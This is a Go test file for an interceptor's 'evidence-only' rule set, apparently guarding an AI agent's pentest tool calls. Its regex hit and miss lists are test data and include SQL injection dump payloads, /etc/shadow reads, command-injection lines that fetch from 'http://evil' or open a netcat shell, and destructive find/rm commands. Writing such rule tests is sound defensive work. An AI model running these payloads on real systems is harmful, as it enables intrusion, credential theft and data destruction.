package db

import (
	"regexp"
	"strings"
	"testing"
)

// 本文件钉住 v7「只取证、不深入」规则集的两件事：七条正则的行为（命中 / 不命中清单与
// 「先命中者胜」的层叠次序照搬同事的用例），以及播种的落库形态与可重复性。
//
// 规则匹配的是整个 tool_input JSON 串，用例按 JSON 形态给出。loadLocked 对编译失败的正则是
// 静默跳过（只记一行日志），所以先逐条编译自检。

// v7Compiled 是一条种子加上它编译好的正则；用例按种子在切片里的顺序评估（priority 从高到低）。
type v7Compiled struct {
	EvidenceOnlyRule
	re *regexp.Regexp
}

func v7CompiledRules(t *testing.T) []v7Compiled {
	t.Helper()
	out := make([]v7Compiled, 0, len(EvidenceOnlyRules()))
	for _, seed := range EvidenceOnlyRules() {
		re, err := regexp.Compile(seed.Pattern)
		if err != nil {
			t.Fatalf("规则 %q 的正则编译失败: %v", seed.Name, err)
		}
		out = append(out, v7Compiled{EvidenceOnlyRule: seed, re: re})
	}
	return out
}

// v7Pattern 取指定名字那条规则的正则。
func v7Pattern(t *testing.T, name string) *regexp.Regexp {
	t.Helper()
	for _, c := range v7CompiledRules(t) {
		if c.Name == name {
			return c.re
		}
	}
	t.Fatalf("规则集里没有 %q", name)
	return nil
}

// v7Evaluate 按 priority 从高到低取第一条命中的规则，与拦截器 MatchCtx 的「先命中者胜」同义。
func v7Evaluate(rules []v7Compiled, input string) (action, name string) {
	for _, r := range rules {
		if r.re.MatchString(input) {
			return r.Action, r.Name
		}
	}
	return "none", ""
}

func TestV7PatternsCompile(t *testing.T) {
	for _, c := range v7CompiledRules(t) {
		if c.re == nil {
			t.Errorf("规则 %q 的正则没有编译出来", c.Name)
		}
	}
}

// TestV7SeedsShape 钉住层叠赖以成立的形态：七条、按 priority 从高到低排列（运行期加载
// 也是这个顺序）、全部低于最低的内置规则（80）——内置的破坏类 / 宿主自保永远先判，
// 这里的放行规则压不过它们。
func TestV7SeedsShape(t *testing.T) {
	seeds := EvidenceOnlyRules()
	if len(seeds) != 7 {
		t.Fatalf("规则集应有 7 条，实际 %d", len(seeds))
	}
	wantPriority := []int{75, 72, 70, 68, 65, 60, 55}
	wantAction := []string{"deny", "deny", "deny", "allow", "allow", "deny", "allow"}
	wantName := []string{
		EvidenceOnlySQLExtractionRuleName, EvidenceOnlyFindMutationRuleName, EvidenceOnlyFileContentRuleName,
		EvidenceOnlySQLFingerprintRuleName, EvidenceOnlyRCEIdentityRuleName, EvidenceOnlyRCENonWhitelistRuleName,
		EvidenceOnlyListingRuleName,
	}
	seen := make(map[string]bool, len(seeds))
	for i, seed := range seeds {
		if seed.Priority != wantPriority[i] || seed.Action != wantAction[i] || seed.Name != wantName[i] {
			t.Errorf("第 %d 条 %q = (%d, %s)，期望 %q = (%d, %s)", i, seed.Name, seed.Priority, seed.Action, wantName[i], wantPriority[i], wantAction[i])
		}
		if seed.Priority >= 80 {
			t.Errorf("%q 的 priority=%d，必须低于 80（最低的内置规则），否则放行规则会压过内置的拒绝", seed.Name, seed.Priority)
		}
		if !strings.HasPrefix(seed.Name, evidenceOnlyRulePrefix) {
			t.Errorf("规则名 %q 应以 %q 开头：管理页按名字认这一组，回滚说明也靠它", seed.Name, evidenceOnlyRulePrefix)
		}
		// 前缀的字面值也钉住：回滚说明写的是「停用或删掉名字以『[内置] 只取证：』开头的规则」。
		if !strings.HasPrefix(seed.Name, "[内置] 只取证：") {
			t.Errorf("规则名 %q 应以 \"[内置] 只取证：\" 开头（回滚说明按这个字面值找规则）", seed.Name)
		}
		if seen[seed.Name] {
			t.Errorf("规则名重复: %q", seed.Name)
		}
		seen[seed.Name] = true
		if strings.TrimSpace(seed.Message) == "" {
			t.Errorf("%q 没有说明", seed.Name)
		}
	}
	// 返回的是副本：调用方改不到播种用的那张表。
	seeds[0].Action = "mutated"
	if EvidenceOnlyRules()[0].Action == "mutated" {
		t.Fatal("EvidenceOnlyRules 返回的应是副本，改动不得影响下一次取值")
	}
}

func TestSQLInjectionExtractionPattern(t *testing.T) {
	re := v7Pattern(t, EvidenceOnlySQLExtractionRuleName)
	hit := []string{
		`{"command":"curl \"http://t/?id=1' UNION SELECT username,password FROM users--\""}`,
		`{"command":"curl \"http://t/?id=1' UNION SELECT 1,2,3 FROM information_schema.tables--\""}`,
		`{"command":"sqlmap -u http://t/?id=1 --dump"}`,
		`{"command":"sqlmap -u http://t/?id=1 -T users --dump-all"}`,
		`{"command":"sqlmap -u http://t/?id=1 --tables -D web"}`,
		`{"command":"sqlmap -u http://t/?id=1 --passwords"}`,
		`{"command":"sqlmap -u http://t/?id=1 --file-read /etc/passwd"}`,
		`{"command":"curl \"http://t/?id=1' AND LOAD_FILE('/etc/passwd')--\""}`,
		`{"command":"curl \"http://t/?id=1' INTO OUTFILE '/tmp/x'--\""}`,
		`{"command":"psql -c \"SELECT * FROM pg_tables\""}`,
		`{"command":"curl \"http://t/?id=1';EXEC xp_cmdshell 'dir'--\""}`,
		`{"command":"curl \"http://t/?id=1' AND (SELECT substr((SELECT password FROM users),1,1))='a'--\""}`,
	}
	for _, s := range hit {
		if !re.MatchString(s) {
			t.Errorf("应命中却放行: %s", s)
		}
	}
	miss := []string{
		`{"command":"curl \"http://t/?id=1' UNION SELECT database(),version(),user()--\""}`, // 纯指纹，无 FROM
		`{"command":"curl \"http://t/?id=1' AND extractvalue(1,concat(0x7e,version()))--\""}`,
		`{"command":"sqlmap -u http://t/?id=1 --current-db"}`,
		`{"command":"sqlmap -u http://t/?id=1 --banner --current-user"}`,
		`{"command":"nmap -sV -p 3306 10.0.0.1"}`,
		`{"command":"python -c \"print('selected tables, from list')\""}`, // 散文式单词不算 SQL
	}
	for _, s := range miss {
		if re.MatchString(s) {
			t.Errorf("误拦: %s", s)
		}
	}
}

func TestFileContentReadPattern(t *testing.T) {
	re := v7Pattern(t, EvidenceOnlyFileContentRuleName)
	hit := []string{
		`{"command":"cat /etc/passwd"}`,
		`{"command":"cat flag.txt"}`,
		`{"command":"tac /app/application.yml"}`,
		`{"command":"head -n 5 /etc/shadow"}`,
		`{"command":"nl /var/www/html/index.php"}`,
		`{"command":"strings /app/bin/server"}`,
		`{"command":"find / -name id_rsa -exec cat {} +"}`,
		`{"command":"type C:\\Windows\\win.ini"}`,
		`{"command":"type config.php.bak"}`,
		`{"command":"powershell Get-Content C:\\inetpub\\web.config"}`,
		`{"command":"findstr /i password C:\\app\\config.xml"}`,
		`{"command":"curl file:///etc/passwd"}`,
		// 正则本身分不清「读目标上的文件」与「读自己工作目录里的文件」：相对路径照样命中。
		// 读自己工作目录这一类的放行靠 intercept 层的本地读豁免，不靠改正则。
		`{"command":"cat enum2.log"}`,
		// 读文件动词不在段首（经容器 / 远端执行器转一手）——同样命中。
		`{"command":"docker exec app cat /app/.env"}`,
	}
	for _, s := range hit {
		if !re.MatchString(s) {
			t.Errorf("应命中却放行: %s", s)
		}
	}
	miss := []string{
		`{"command":"ls -la /etc"}`,
		`{"command":"dir C:\\inetpub"}`,
		`{"command":"find / -name \"*.pem\" 2>/dev/null"}`,
		`{"command":"tree /app"}`,
		`{"command":"echo hi | cat"}`,   // 无文件参数
		`{"command":"cat README"}`,      // 无路径特征，交给 LLM 兜底
		`{"command":"curl http://t/a"}`, // 普通请求
	}
	for _, s := range miss {
		if re.MatchString(s) {
			t.Errorf("误拦: %s", s)
		}
	}
}

func TestRCEIdentityAllowPattern(t *testing.T) {
	re := v7Pattern(t, EvidenceOnlyRCEIdentityRuleName)
	hit := []string{
		`{"command":"curl \"http://t/?id=1;whoami\""}`,
		`{"command":"curl \"http://t/?id=1%3Bid\""}`,
		`{"command":"curl \"http://t/ping?cmd=whoami\""}`,
		`{"command":"curl \"http://t/ping?cmd=whoami&do=1\""}`,
		`{"command":"curl \"http://t/ping?cmd=dir C:\\inetpub\""}`,
		`{"command":"curl http://t/rce -d \"cmd=whoami\""}`,
		`{"command":"curl http://t/rce --data-raw 'cmd=id'"}`,
		`{"command":"whoami"}`,
		`{"command":"echo %username%"}`,
		`{"command":"result=$(whoami)"}`,
	}
	for _, s := range hit {
		if !re.MatchString(s) {
			t.Errorf("应放行却未命中白名单: %s", s)
		}
	}
	// 白名单必须「干净完整」：拼接其他命令的载荷不得命中放行。
	miss := []string{
		`{"command":"curl \"http://t/?id=1;whoami;cat /etc/passwd\""}`,
		`{"command":"curl \"http://t/ping?cmd=whoami;cat /etc/passwd\""}`,
		`{"command":"curl \"http://t/ping?cmd=cat /etc/passwd\""}`,
		`{"command":"curl http://t/rce -d \"cmd=id;wget http://evil/x.sh\""}`,
		`{"command":"whoamicat"}`,
	}
	for _, s := range miss {
		if re.MatchString(s) {
			t.Errorf("拼接载荷不得命中白名单: %s", s)
		}
	}
}

func TestRCENonWhitelistPattern(t *testing.T) {
	re := v7Pattern(t, EvidenceOnlyRCENonWhitelistRuleName)
	hit := []string{
		`{"command":"curl \"http://t/?id=1;cat /etc/passwd\""}`,
		`{"command":"curl \"http://t/?id=1|wget http://evil/x.sh\""}`,
		`{"command":"curl \"http://t/?id=1%0Anc -e /bin/sh 1.2.3.4 4444\""}`,
		`{"command":"curl \"http://t/ping?cmd=cat%20/etc/passwd\""}`,
		`{"command":"curl \"http://t/ping?cmd=type C:\\boot.ini\""}`,
		`{"command":"curl http://t/rce -d \"cmd=cat /etc/passwd\""}`,
		`{"command":"curl http://t/rce -d \"cmd=id;cat /etc/passwd\""}`,
		`{"command":"Write exp.py {\"cmd\":\"cat /etc/passwd\"}"}`,
		`{"command":"curl \"http://t/?id=1;certutil -urlcache -f http://evil/x.exe x.exe\""}`,
	}
	for _, s := range hit {
		if !re.MatchString(s) {
			t.Errorf("应命中却放行: %s", s)
		}
	}
	miss := []string{
		`{"command":"curl \"http://t/fonts.css?v=1|woff2\""}`,     // 非命令词
		`{"command":"curl \"http://t/;jsessionid=abc\""}`,         // 矩阵参数
		`{"command":"curl \"http://t/a?category=5\""}`,            // cat 前缀但非独立命令
		`{"command":"curl \"http://t/api?redirect=/home\""}`,      // 常规参数
		`{"command":"cd /tmp && echo done"}`,                      // 本地链式命令不在拦截范围
		`{"command":"python -c \"import os; os.system('id')\"}"}`, // 代码形态，交给 LLM 兜底
		`{"command":"nmap -p 80 10.0.0.1"}`,
	}
	for _, s := range miss {
		if re.MatchString(s) {
			t.Errorf("误拦: %s", s)
		}
	}
}

// TestFindMutationPattern：find 的删除与执行类参数。两条放行规则都把 find 当列目录命令放行
// （URL 分隔符之后的 find、find -name），这一条排在它们之上。find 必须是一条命令的开头——行首，
// 或跟在分隔符 / 引号 / URL 编码的分隔符之后——所以「提到」它的文字（echo "use find -delete"）不算。
func TestFindMutationPattern(t *testing.T) {
	re := v7Pattern(t, EvidenceOnlyFindMutationRuleName)
	hit := []string{
		`{"command":"find / -name \"*.pem\" -delete"}`,
		`{"command":"find . -exec rm -rf {} +"}`,
		`{"command":"find /var/www -type f -execdir sh -c 'id' {} +"}`,
		`{"command":"sudo find / -ok rm {} ;"}`,
		`{"command":"find / -okdir ls {} ;"}`,
		`{"command":"find / -fprint /tmp/x"}`,
		`{"command":"find / -fprint0 /tmp/keys.txt"}`,
		`{"command":"find /var/www -type f -fprintf /tmp/l.txt '%p\\n'"}`,
		`{"command":"find / -fls /tmp/x"}`,
		// 命令注入载荷里的 find：URL 分隔符之后、命令参数里。
		`{"command":"curl \"http://t/?id=1;find / -name '*.pem' -delete\""}`,
		`{"command":"curl \"http://t/?id=1%3Bfind%20/%20-name%20x%20-delete\""}`,
		`{"command":"curl \"http://t/?id=1%0Afind%20/%20-exec%20rm%20{}%20+\""}`,
		`{"command":"curl \"http://t/ping?cmd=find%20/%20-delete\""}`,
		`{"command":"curl http://t/rce -d \"cmd=find . -exec cat {} +\""}`,
		// 经别的执行器转一手。
		`{"command":"sh -c \"find / -delete\""}`,
		`{"command":"bash -c 'find . -exec rm {} ;'"}`,
		`{"command":"sh -c 'find / -name \"*.key\" -delete'"}`,
		"find /tmp -name x -delete\nls",
		`{"command":"  find / -delete"}`,
	}
	for _, s := range hit {
		if !re.MatchString(s) {
			t.Errorf("应命中却放行: %s", s)
		}
	}
	miss := []string{
		// 列名字、列详情：放行规则的事。
		`{"command":"find / -name \"*.key\" 2>/dev/null"}`,
		`{"command":"find . -maxdepth 2 -iname \"*.conf\""}`,
		`{"command":"find /var/log -type f -ls"}`,
		`{"command":"curl \"http://t/?id=1;find / -name \\\"*.key\\\"\""}`,
		`{"command":"ls -la /etc"}`,
		// 只是提到它的文字：find 不在一条命令的开头。
		`{"command":"echo \"use find -delete with care\""}`,
		`{"command":"echo find -exec rm"}`,
		// 危险参数属于后面的另一条命令，不是 find 的。
		`{"command":"find / -name x; rm -rf /tmp/p"}`,
		`{"command":"find / -name x && curl http://t/x?y=-delete"}`,
		`{"command":"findings -delete"}`,
		// 危险参数在另一个字段里：JSON 语法把两个字段拼到一起，不算 find 的参数。
		`{"command":"find / -name x","description":"cleanup with -delete later"}`,
	}
	for _, s := range miss {
		if re.MatchString(s) {
			t.Errorf("误拦: %s", s)
		}
	}
}

// TestV7PrioritySemantics 走整组规则的层叠：deny 在上、allow 在下，每一类都是
// 「白名单放行、其余全拦」。这里的「allow」只表示轮到的是放行规则；运行期它不产生放行判定，
// 只结束只取证这一层（intercept 包的 evidenceOnlyAllow）。
func TestV7PrioritySemantics(t *testing.T) {
	rules := v7CompiledRules(t)
	cases := []struct {
		input  string
		action string
	}{
		// SQL 注入：指纹放行
		{`{"command":"curl \"http://t/?id=1' UNION SELECT database(),version(),user()--\""}`, "allow"},
		{`{"command":"curl \"http://t/?id=1' AND extractvalue(1,concat(0x7e,database()))--\""}`, "allow"},
		{`{"command":"sqlmap -u http://t/?id=1 --current-db --banner"}`, "allow"},
		// SQL 注入：读其他数据被拦（deny 75 先于 allow 68）
		{`{"command":"sqlmap -u http://t/?id=1 --dump --current-db"}`, "deny"},
		{`{"command":"curl \"http://t/?id=1' UNION SELECT version(),password FROM mysql.user--\""}`, "deny"},
		// RCE：身份命令放行
		{`{"command":"curl \"http://t/ping?cmd=whoami\""}`, "allow"},
		{`{"command":"curl \"http://t/?id=1;uname -a\""}`, "allow"},
		// RCE：非白名单命令被拦（deny 60 兜住 allow 65 放不进的载荷）
		{`{"command":"curl \"http://t/ping?cmd=cat%20/etc/passwd\""}`, "deny"},
		{`{"command":"curl \"http://t/?id=1;whoami;cat /etc/passwd\""}`, "deny"},
		{`{"command":"curl \"http://t/?id=1;wget http://evil/x.sh\""}`, "deny"},
		// 敏感信息：列名字放行、读内容被拦
		{`{"command":"ls -la /etc"}`, "allow"},
		{`{"command":"find / -name \"*.key\" 2>/dev/null"}`, "allow"},
		{`{"command":"cat /etc/passwd"}`, "deny"},
		{`{"command":"find / -name x -exec cat {} +"}`, "deny"},
		// find 的删除与执行类参数：两条放行规则都放 find，这一条在它们之上（deny 72）
		{`{"command":"curl \"http://t/?id=1;find / -name '*.pem' -delete\""}`, "deny"},
		{`{"command":"find . -exec rm -rf {} +"}`, "deny"},
		{`{"command":"curl \"http://t/ping?cmd=find%20/%20-delete\""}`, "deny"},
		// 七条都不管的：没有动作（往下交给更低优先级的规则与语义判官）
		{`{"command":"nmap -sV -p 443 t.example"}`, "none"},
	}
	for _, c := range cases {
		action, rule := v7Evaluate(rules, c.input)
		if action != c.action {
			t.Errorf("期望 %s 实得 %s（规则: %s）: %s", c.action, action, rule, c.input)
		}
	}
}

// TestSeedDefaultInterceptRulesV7 钉住规则集的落库形态与可重复性，以及 v7 播过种的老库怎么补上
// 后来加的那一条（v8）。
//
// db.Open 已经在 seedBuiltins 里跑过 v7（规则与标记通常都已存在），所以每个子用例开头先把标记、
// 规则清回「未播种」；Cleanup 再清一次（下次 Open 会自动补回）。
func TestSeedDefaultInterceptRulesV7(t *testing.T) {
	d, err := Open(testDSN(t))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = d.Close() })

	names := make([]string, 0, len(EvidenceOnlyRules()))
	for _, seed := range EvidenceOnlyRules() {
		names = append(names, seed.Name)
	}
	reset := func() {
		if _, err := d.Exec(`DELETE FROM settings WHERE key IN ('intercept_default_rules_v7', 'intercept_default_rules_v8')`); err != nil {
			t.Fatal(err)
		}
		if _, err := d.Exec(`DELETE FROM intercept_rules WHERE name = ANY($1)`, names); err != nil {
			t.Fatal(err)
		}
	}
	reset()
	t.Cleanup(reset) // 先 reset，再关库（Close 已先登记）
	seed := func(t *testing.T) {
		t.Helper()
		if err := d.seedDefaultInterceptRulesV7(); err != nil {
			t.Fatalf("播种: %v", err)
		}
	}

	t.Run("七条的落库形态，播种两次不重复", func(t *testing.T) {
		reset()
		seed(t)
		seed(t)
		var count int
		if err := d.QueryRow(`SELECT count(*) FROM intercept_rules WHERE name = ANY($1)`, names).Scan(&count); err != nil {
			t.Fatal(err)
		}
		if count != len(EvidenceOnlyRules()) {
			t.Fatalf("规则应恰好 %d 条，实际 %d 条（第二次播种不得新增）", len(EvidenceOnlyRules()), count)
		}
		// 按运行期的加载顺序读回来，与种子逐条对照。
		rows, err := d.Query(`SELECT name, class, action, priority, enabled, match_target, match_type, pattern, message,
			timeout_enabled, timeout_seconds, timeout_action
			FROM intercept_rules WHERE name = ANY($1) ORDER BY priority DESC`, names)
		if err != nil {
			t.Fatal(err)
		}
		defer rows.Close()
		i := 0
		for rows.Next() {
			var (
				name, class, action, matchTarget, matchType, pattern, message, timeoutAction string
				priority                                                                     int
				enabled, timeoutEnabled                                                      bool
				timeoutSeconds                                                               int
			)
			if err := rows.Scan(
				&name, &class, &action, &priority, &enabled, &matchTarget, &matchType, &pattern, &message,
				&timeoutEnabled, &timeoutSeconds, &timeoutAction,
			); err != nil {
				t.Fatal(err)
			}
			if i >= len(EvidenceOnlyRules()) {
				t.Fatalf("多出一条规则 %q", name)
			}
			want := EvidenceOnlyRules()[i]
			// class 是 evidence_only：只在档位显式启用时参与匹配，启用后动作照规则原样。
			// 匹配面是 tool_input / regex。超时三列是种子的固定形态（三条 deny 用不到审批超时）。
			if name != want.Name || class != ClassEvidenceOnly || action != want.Action || priority != want.Priority || !enabled {
				t.Errorf("落库 = (%q, %q, %q, %d, %v)，期望 (%q, %q, %q, %d, true)",
					name, class, action, priority, enabled, want.Name, ClassEvidenceOnly, want.Action, want.Priority)
			}
			if matchTarget != "tool_input" || matchType != "regex" || pattern != want.Pattern || message != want.Message {
				t.Errorf("%q 的匹配面或说明与种子不一致：target=%q type=%q pattern 相同=%v message 相同=%v",
					name, matchTarget, matchType, pattern == want.Pattern, message == want.Message)
			}
			if timeoutEnabled || timeoutSeconds != 60 || timeoutAction != "deny" {
				t.Errorf("%q 的超时 = (%v, %d, %q)，期望 (false, 60, deny)", name, timeoutEnabled, timeoutSeconds, timeoutAction)
			}
			i++
		}
		if err := rows.Err(); err != nil {
			t.Fatal(err)
		}
		if i != len(EvidenceOnlyRules()) {
			t.Fatalf("读回 %d 条，期望 %d 条", i, len(EvidenceOnlyRules()))
		}
		var flag string
		if err := d.QueryRow(`SELECT value FROM settings WHERE key='intercept_default_rules_v7'`).Scan(&flag); err != nil {
			t.Fatalf("读标记: %v", err)
		}
		if flag != "done" {
			t.Fatalf("标记应为 done，实际 %q", flag)
		}
	})

	t.Run("人工改动不被覆盖、被停用的不复活", func(t *testing.T) {
		reset()
		seed(t)
		const edited = "[内置] 只取证：管理员改过的说明"
		const disable = `UPDATE intercept_rules SET enabled=false, message=$2, priority=1 WHERE name=$1`
		if _, err := d.Exec(disable, EvidenceOnlySQLExtractionRuleName, edited); err != nil {
			t.Fatal(err)
		}
		// 只清标记（模拟还没写过标记的库），规则留着；再播一次不得覆盖、不得复活。
		if _, err := d.Exec(`DELETE FROM settings WHERE key = 'intercept_default_rules_v7'`); err != nil {
			t.Fatal(err)
		}
		seed(t)
		var enabled bool
		var message string
		var priority int
		const read = `SELECT enabled, message, priority FROM intercept_rules WHERE name=$1`
		if err := d.QueryRow(read, EvidenceOnlySQLExtractionRuleName).Scan(&enabled, &message, &priority); err != nil {
			t.Fatal(err)
		}
		if enabled || message != edited || priority != 1 {
			t.Errorf("再次播种覆盖了人工改动：enabled=%v message 相同=%v priority=%d", enabled, message == edited, priority)
		}
		// 标记丢了但规则还在：按名字判重，不得插出第二条同名的。
		var count int
		if err := d.QueryRow(`SELECT count(*) FROM intercept_rules WHERE name = ANY($1)`, names).Scan(&count); err != nil {
			t.Fatal(err)
		}
		if count != len(EvidenceOnlyRules()) {
			t.Fatalf("标记丢失后再次播种应仍是 %d 条，实际 %d 条（按名字判重失效）", len(EvidenceOnlyRules()), count)
		}
	})

	t.Run("v7 播过种的老库：启动时由 v8 补上 find 那一条，且只补这一条", func(t *testing.T) {
		reset()
		// 老库的样子：v7 的标记已写、find 那一条还不存在（其余几条老库里本来就有，这里放不放都一样）。
		if _, err := d.Exec(`INSERT INTO settings(key,value) VALUES('intercept_default_rules_v7','done')
ON CONFLICT(key) DO UPDATE SET value=EXCLUDED.value,updated_at=now()`); err != nil {
			t.Fatal(err)
		}
		// 走真实启动路径：v7 见标记已写直接返回，find 那一条只能来自 v8。
		reopened, err := Open(testDSN(t))
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = reopened.Close() })
		const countOf = `SELECT count(*) FROM intercept_rules WHERE name = ANY($1)`
		var count int
		if err := reopened.QueryRow(countOf, []string{EvidenceOnlyFindMutationRuleName}).Scan(&count); err != nil {
			t.Fatal(err)
		}
		if count != 1 {
			t.Fatalf("find 那一条应恰好 1 条，实际 %d 条", count)
		}
		if err := reopened.QueryRow(countOf, names).Scan(&count); err != nil {
			t.Fatal(err)
		}
		if count != 1 {
			t.Fatalf("v7 标记已写的库不该再插其余几条，实际共 %d 条", count)
		}
		var flag string
		if err := reopened.QueryRow(`SELECT value FROM settings WHERE key='intercept_default_rules_v8'`).Scan(&flag); err != nil || flag != "done" {
			t.Fatalf("v8 标记应为 done，实际 %q err=%v", flag, err)
		}
		// 再启动一次、再直接播一次：都不重复。
		if err := reopened.seedDefaultInterceptRulesV8(); err != nil {
			t.Fatalf("再次播种 v8: %v", err)
		}
		again, err := Open(testDSN(t))
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = again.Close() })
		if err := again.QueryRow(countOf, []string{EvidenceOnlyFindMutationRuleName}).Scan(&count); err != nil {
			t.Fatal(err)
		}
		if count != 1 {
			t.Fatalf("重复播种后 find 那一条应仍是 1 条，实际 %d 条", count)
		}
	})

	t.Run("启动播种链里有它：清掉标记与规则后再启动会补回", func(t *testing.T) {
		reset()
		// 走真实启动路径（Open → seedBuiltins），不直接调 seedDefaultInterceptRulesV7：
		// 钉的是「链上接了它」，漏接的话老库永远等不到这七条。
		reopened, err := Open(testDSN(t))
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = reopened.Close() })
		var count int
		if err := reopened.QueryRow(`SELECT count(*) FROM intercept_rules WHERE name = ANY($1)`, names).Scan(&count); err != nil {
			t.Fatal(err)
		}
		if count != len(EvidenceOnlyRules()) {
			t.Fatalf("重新启动后应有 %d 条，实际 %d 条", len(EvidenceOnlyRules()), count)
		}
		var flag string
		if err := reopened.QueryRow(`SELECT value FROM settings WHERE key='intercept_default_rules_v7'`).Scan(&flag); err != nil {
			t.Fatalf("读标记: %v（启动后应已写）", err)
		}
	})
}
